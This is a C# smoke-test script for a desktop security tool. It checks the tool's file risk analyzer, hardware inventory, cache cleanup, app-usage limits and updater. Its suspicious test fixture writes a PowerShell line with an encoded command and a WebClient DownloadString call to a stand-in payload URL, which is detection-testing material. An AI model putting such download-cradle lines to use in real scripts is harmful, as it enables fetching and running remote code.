using RedShield.Desktop.Services;

var root = Path.Combine(Path.GetTempPath(), "RedShield-AI-Smoke-" + Guid.NewGuid().ToString("N"));
Directory.CreateDirectory(root);
try
{
    var analyzer = new AiDefenseService();
    var harmless = Path.Combine(root, "harmless.txt");
    await File.WriteAllTextAsync(harmless, "RED SHIELD AI analyzer benign smoke fixture. No commands or executable bytes.");
    var safe = await analyzer.AnalyzeFileAsync(harmless);
    if (safe.Sha256.Length != 64 || safe.RiskScore > 25 || safe.SampledBytes != new FileInfo(harmless).Length)
        throw new InvalidOperationException($"Benign fixture failed: hash={safe.Sha256.Length}, risk={safe.RiskScore}, sample={safe.SampledBytes}.");

    var suspicious = Path.Combine(root, "review-me.ps1");
    await File.WriteAllTextAsync(suspicious,
        "$x = 'sample'; powershell -EncodedCommand RwBlAHQALQBTAGUAcgB2AGkAYwBlAA==; " +
        "[System.Convert]::FromBase64String('AA=='); (New-Object Net.WebClient).DownloadString('https://example.invalid/payload')");
    var risky = await analyzer.AnalyzeFileAsync(suspicious);
    if (risky.Sha256.Length != 64 || risky.RiskScore <= safe.RiskScore || risky.Evidence.Count == 0)
        throw new InvalidOperationException($"Suspicious fixture was not differentiated: safe={safe.RiskScore}, suspicious={risky.RiskScore}.");

    var largeSample = Path.Combine(root, "multi-point.ps1");
    await using (var stream = new FileStream(largeSample, FileMode.CreateNew, FileAccess.ReadWrite, FileShare.None))
    {
        stream.SetLength(5L * 1024 * 1024);
        stream.Position = 2L * 1024 * 1024 + 128 * 1024;
        var indicator = System.Text.Encoding.ASCII.GetBytes("$client.DownloadString('sample')");
        await stream.WriteAsync(indicator);
    }
    var multiPoint = await analyzer.AnalyzeFileAsync(largeSample);
    if (multiPoint.SampledBytes != 3 * 1024 * 1024 ||
        !multiPoint.Evidence.Any(x => x.Code == "REMOTE_SCRIPT"))
        throw new InvalidOperationException(
            $"Middle sample was not inspected: sampled={multiPoint.SampledBytes}, evidence={string.Join(",", multiPoint.Evidence.Select(x => x.Code))}.");

    var diagnostics = new PcDiagnosticsService();
    var hardware = diagnostics.ReadHardwareSnapshot();
    if (hardware.LogicalProcessors < 1 || hardware.TotalRamBytes == 0)
        throw new InvalidOperationException("PC hardware inventory did not return usable CPU/RAM metadata.");

    var cachePlan = new SafeCacheCleanupService().BuildPlan();
    if (cachePlan.Targets.Any(x =>
        x.Name.Contains("Documents", StringComparison.OrdinalIgnoreCase) ||
        x.Name.Contains("Downloads", StringComparison.OrdinalIgnoreCase) ||
        x.Name.Contains("Cookies", StringComparison.OrdinalIgnoreCase)))
        throw new InvalidOperationException("Cache plan contains a personal-data location.");

    using var usage = new AppUsageService();
    usage.SetDailyLimit("redshield-smoke-test.exe", 45);
    if (!usage.GetDailyLimits().TryGetValue("redshield-smoke-test.exe", out var savedLimit) || savedLimit != 45)
        throw new InvalidOperationException("Per-app usage limit did not persist.");
    usage.RemoveDailyLimit("redshield-smoke-test.exe");
    usage.Start();
    await Task.Delay(5500);
    var usageSummary = usage.GetSummary(7);
    if (usageSummary.TodayApps.Count > 30 || usageSummary.DeviceActiveSecondsLast7Days < 0)
        throw new InvalidOperationException("App usage summary returned invalid values.");

    var updater = new UpdateService();
    var updateResult = await updater.CheckForUpdatesAsync("0.0.1");
    if (!updateResult.Success || !updateResult.UpdateAvailable || updateResult.Release is null)
        throw new InvalidOperationException("Updater could not find a newer official release.");
    var releaseAssetName = Path.GetFileName(new Uri(updateResult.Release.SetupDownloadUrl).AbsolutePath);
    var expectedAssetNames = new[]
    {
        $"RedShield_{updateResult.Release.Version}_Setup_x64.exe",
        $"KhangSinhVirus_{updateResult.Release.Version}_Setup_x64.exe"
    };
    if (!expectedAssetNames.Contains(releaseAssetName, StringComparer.OrdinalIgnoreCase) ||
        !updateResult.Release.ChecksumDownloadUrl.EndsWith(".sha256", StringComparison.OrdinalIgnoreCase))
        throw new InvalidOperationException("Updater did not resolve the matching installer and SHA-256 sidecar.");

    Console.WriteLine(
        $"RED SHIELD 4.3.1 free-edition and updater smoke tests passed. benign={safe.RiskScore}, suspicious={risky.RiskScore}, " +
        $"multiPointSamples={multiPoint.SampledBytes}, cpuThreads={hardware.LogicalProcessors}, " +
        $"drives={hardware.Drives.Count}, cacheFiles={cachePlan.Files.Count}, trackedApps={usageSummary.TodayApps.Count}.");
}
finally
{
    try { Directory.Delete(root, recursive: true); } catch { }
}
